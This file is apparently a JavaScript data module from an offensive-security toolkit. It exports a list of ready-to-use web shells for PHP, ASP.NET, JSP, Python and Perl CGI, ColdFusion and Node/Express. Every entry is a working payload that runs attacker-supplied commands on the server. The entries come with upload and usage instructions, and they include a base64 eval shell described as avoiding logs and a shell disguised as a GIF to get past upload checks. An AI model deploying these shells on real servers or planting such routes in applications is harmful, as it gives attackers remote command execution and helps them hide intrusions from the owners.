export const WEBSHELLS = [
  {
    id: 'php-simple',
    name: 'PHP Simple',
    description: 'One-line PHP web shell via GET parameter.',
    language: 'php',
    filename: 'shell.php',
    payload: `<?php system($_GET['cmd']); ?>`,
    usage: 'http://target/shell.php?cmd=whoami',
  },
  {
    id: 'php-multi',
    name: 'PHP Multi-Function',
    description: 'Tries exec, system, shell_exec, passthru in order.',
    language: 'php',
    filename: 'shell.php',
    payload: `<?php
$cmd = $_REQUEST['cmd'];
$out = '';
if (function_exists('system'))         { ob_start(); system($cmd); $out = ob_get_clean(); }
elseif (function_exists('exec'))       { exec($cmd, $o); $out = implode("\\n", $o); }
elseif (function_exists('shell_exec')) { $out = shell_exec($cmd); }
elseif (function_exists('passthru'))   { ob_start(); passthru($cmd); $out = ob_get_clean(); }
elseif (function_exists('popen'))      { $h = popen($cmd, 'r'); $out = fread($h, 4096); pclose($h); }
echo '<pre>' . htmlspecialchars($out) . '</pre>';
?>
<form><input name="cmd" style="width:300px"><input type="submit" value="Run"></form>`,
    usage: 'POST or GET ?cmd=id',
  },
  {
    id: 'php-post',
    name: 'PHP POST (Stealthy)',
    description: 'Evaluates base64-decoded PHP from POST body — no GET params in logs.',
    language: 'php',
    filename: 'shell.php',
    payload: `<?php @eval(base64_decode($_POST['c'])); ?>`,
    usage: "POST: c=$(echo 'system(\"id\");' | base64)",
  },
  {
    id: 'php-image',
    name: 'PHP Image Disguise',
    description: 'PHP shell disguised as a GIF — bypasses extension checks.',
    language: 'php',
    filename: 'shell.php.gif',
    payload: `GIF89a
<?php system($_GET['cmd']); ?>`,
    usage: 'Rename to .php after upload. Some servers execute based on content not extension.',
  },
  {
    id: 'aspx',
    name: 'ASPX (IIS / Windows)',
    description: 'ASP.NET web shell for IIS servers — C# ProcessStartInfo.',
    language: 'aspx',
    filename: 'shell.aspx',
    payload: `<%@ Page Language="C#" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
void Page_Load(object sender, EventArgs e) {
    string cmd = Request["cmd"];
    if (cmd != null) {
        ProcessStartInfo psi = new ProcessStartInfo("cmd.exe", "/c " + cmd) {
            RedirectStandardOutput = true,
            RedirectStandardError  = true,
            UseShellExecute        = false,
            CreateNoWindow         = true
        };
        Process p = Process.Start(psi);
        string output = p.StandardOutput.ReadToEnd() + p.StandardError.ReadToEnd();
        Response.Write("<pre>" + Server.HtmlEncode(output) + "</pre>");
    }
}
</script>
<form method="post">
  <input name="cmd" style="width:400px" placeholder="whoami" />
  <input type="submit" value="Run" />
</form>`,
    usage: 'Upload to IIS. Browse to shell.aspx?cmd=whoami or use the form.',
  },
  {
    id: 'jsp',
    name: 'JSP (Tomcat / JBoss)',
    description: 'JSP web shell for Java application servers.',
    language: 'java',
    filename: 'shell.jsp',
    payload: `<%@ page import="java.util.*,java.io.*" %>
<%
String cmd = request.getParameter("cmd");
if (cmd != null) {
    Process p = Runtime.getRuntime().exec(new String[]{"/bin/bash", "-c", cmd});
    InputStream in = p.getInputStream();
    byte[] b = new byte[65536];
    int n;
    StringBuilder sb = new StringBuilder();
    while ((n = in.read(b)) != -1) sb.append(new String(b, 0, n));
    out.print("<pre>" + sb.toString().replace("<","&lt;") + "</pre>");
    p.waitFor();
}
%>
<form><input name="cmd" style="width:300px"><input type="submit" value="Run"></form>`,
    usage: 'Deploy to Tomcat/JBoss/GlassFish. Use ?cmd=id',
  },
  {
    id: 'python-cgi',
    name: 'Python CGI',
    description: 'Python CGI web shell — requires CGI module enabled in Apache/nginx.',
    language: 'python',
    filename: 'shell.py',
    payload: `#!/usr/bin/env python3
import cgi, subprocess
print("Content-Type: text/html\\n")
form = cgi.FieldStorage()
cmd  = form.getvalue('cmd', 'id')
out  = subprocess.getoutput(cmd)
print(f"<pre>{out}</pre>")
print('<form><input name="cmd" style="width:300px"><input type="submit" value="Run"></form>')`,
    usage: 'Place in cgi-bin/. chmod +x shell.py',
  },
  {
    id: 'perl-cgi',
    name: 'Perl CGI',
    description: 'Perl CGI web shell.',
    language: 'perl',
    filename: 'shell.pl',
    payload: `#!/usr/bin/perl
use CGI qw(:standard);
print header();
my $cmd = param('cmd') || 'id';
print "<pre>" . \`$cmd 2>&1\` . "</pre>";
print start_form() . textfield('cmd') . submit() . end_form();`,
    usage: 'Place in cgi-bin/shell.pl and chmod +x.',
  },
  {
    id: 'coldfusion',
    name: 'ColdFusion',
    description: 'ColdFusion (CFML) web shell for CF application servers.',
    language: 'cfml',
    filename: 'shell.cfm',
    payload: `<cfexecute name="cmd.exe" arguments="/c #url.cmd#" variable="output" timeout="5" />
<pre>#output#</pre>
<form><input name="cmd"><input type="submit"></form>`,
    usage: '?cmd=whoami on ColdFusion servers.',
  },
  {
    id: 'node-express',
    name: 'Node.js (Express route)',
    description: 'Node.js web shell as an Express middleware snippet.',
    language: 'javascript',
    filename: 'shell.js',
    payload: `const { exec } = require('child_process');
// Inject this route into an Express app:
app.get('/shell', (req, res) => {
  exec(req.query.cmd || 'id', (err, stdout, stderr) => {
    res.send('<pre>' + (stdout || stderr) + '</pre>');
  });
});`,
    usage: '?cmd=id on /shell endpoint',
  },
];
